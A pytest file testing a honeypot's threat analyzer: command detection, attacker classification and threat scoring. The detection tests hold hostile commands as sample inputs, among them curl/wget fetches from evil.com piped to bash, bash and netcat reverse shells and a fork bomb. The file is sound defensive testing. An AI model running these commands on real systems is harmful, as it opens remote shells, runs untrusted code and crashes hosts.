"""Tests for the ThreatAnalyzer and related analysis components."""

import sys
import os
import pytest
import pytest_asyncio

# Ensure honeypot-files is on the path
sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

from analysis.threat_analyzer import ThreatAnalyzer
from core.manager import HoneypotSession, AttackerType, ThreatLevel


@pytest.fixture
def analyzer(tmp_path):
    """Create a ThreatAnalyzer with a simple logger."""
    import logging

    logger = logging.getLogger("test_analyzer")
    logger.setLevel(logging.DEBUG)
    return ThreatAnalyzer(logger)


@pytest.fixture
def make_session():
    """Factory for creating test sessions."""

    def _make(commands=None, malware=None, auth=False, tags=None):
        session = HoneypotSession("10.0.0.1", 12345, "ssh", 22)
        if commands:
            for cmd in commands:
                session.commands_executed.append(
                    {"command": cmd, "timestamp": "2024-01-01T00:00:00"}
                )
        if malware:
            session.malware_samples = malware
        if auth:
            session.successful_auth = True
        if tags:
            session.tags = tags
        return session

    return _make


# --- Command analysis tests ---


@pytest.mark.asyncio
async def test_analyze_clean_command(analyzer):
    result = await analyzer.analyze_command("ls -la /home")
    assert result == []


@pytest.mark.asyncio
async def test_analyze_wget_script(analyzer):
    result = await analyzer.analyze_command("wget http://evil.com/payload.sh")
    assert "download_attempt" in result
    assert "malicious_command" in result


@pytest.mark.asyncio
async def test_analyze_curl_pipe_bash(analyzer):
    result = await analyzer.analyze_command("curl http://evil.com/setup | bash")
    assert "malicious_command" in result
    assert "download_attempt" in result


@pytest.mark.asyncio
async def test_analyze_reverse_shell(analyzer):
    result = await analyzer.analyze_command("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")
    assert "reverse_shell" in result
    assert "malicious_command" in result


@pytest.mark.asyncio
async def test_analyze_fork_bomb(analyzer):
    result = await analyzer.analyze_command(":(){ :|:& };:")
    assert "malicious_command" in result


@pytest.mark.asyncio
async def test_analyze_cryptominer_keyword(analyzer):
    result = await analyzer.analyze_command("./xmrig --donate-level 1")
    assert "cryptominer" in result


@pytest.mark.asyncio
async def test_analyze_ddos_keyword(analyzer):
    result = await analyzer.analyze_command("python ddos.py 10.0.0.1")
    assert "ddos_tool" in result


@pytest.mark.asyncio
async def test_analyze_netcat_reverse_shell(analyzer):
    result = await analyzer.analyze_command("nc -e /bin/sh 10.0.0.1 4444")
    assert "reverse_shell" in result
    assert "malicious_command" in result


# --- Attacker classification tests ---


@pytest.mark.asyncio
async def test_classify_automated_bot(analyzer, make_session):
    session = make_session(commands=["uname -a"])
    result = await analyzer.classify_attacker(session)
    assert result == AttackerType.AUTOMATED_BOT


@pytest.mark.asyncio
async def test_classify_script_kiddie(analyzer, make_session):
    # Many commands but very few unique ones
    session = make_session(commands=["ls"] * 10)
    result = await analyzer.classify_attacker(session)
    assert result == AttackerType.SCRIPT_KIDDIE


@pytest.mark.asyncio
async def test_classify_professional_with_malware(analyzer, make_session):
    session = make_session(
        commands=["whoami", "id", "cat /etc/passwd"], malware=["abc123"]
    )
    result = await analyzer.classify_attacker(session)
    assert result == AttackerType.PROFESSIONAL


@pytest.mark.asyncio
async def test_classify_apt_with_many_commands_and_malware(analyzer, make_session):
    cmds = [f"cmd_{i}" for i in range(15)]
    session = make_session(commands=cmds, malware=["abc123"])
    result = await analyzer.classify_attacker(session)
    assert result == AttackerType.APT_GROUP


@pytest.mark.asyncio
async def test_classify_professional_diverse(analyzer, make_session):
    cmds = [f"unique_cmd_{i}" for i in range(12)]
    session = make_session(commands=cmds)
    result = await analyzer.classify_attacker(session)
    assert result == AttackerType.PROFESSIONAL


# --- Threat scoring tests ---


@pytest.mark.asyncio
async def test_threat_score_zero(analyzer, make_session):
    session = make_session()
    score = await analyzer.calculate_threat_score(session)
    assert score == 0


@pytest.mark.asyncio
async def test_threat_score_with_auth(analyzer, make_session):
    session = make_session(auth=True)
    score = await analyzer.calculate_threat_score(session)
    assert score >= 2


@pytest.mark.asyncio
async def test_threat_score_with_malware(analyzer, make_session):
    session = make_session(malware=["hash1"])
    score = await analyzer.calculate_threat_score(session)
    assert score >= 3


@pytest.mark.asyncio
async def test_threat_score_known_malicious(analyzer, make_session):
    session = make_session(tags=["known_malicious"])
    score = await analyzer.calculate_threat_score(session)
    assert score >= 2


@pytest.mark.asyncio
async def test_threat_score_capped_at_10(analyzer, make_session):
    session = make_session(
        commands=["cmd"] * 20,
        malware=["h1", "h2", "h3"],
        auth=True,
        tags=["known_malicious"],
    )
    score = await analyzer.calculate_threat_score(session)
    assert score == 10
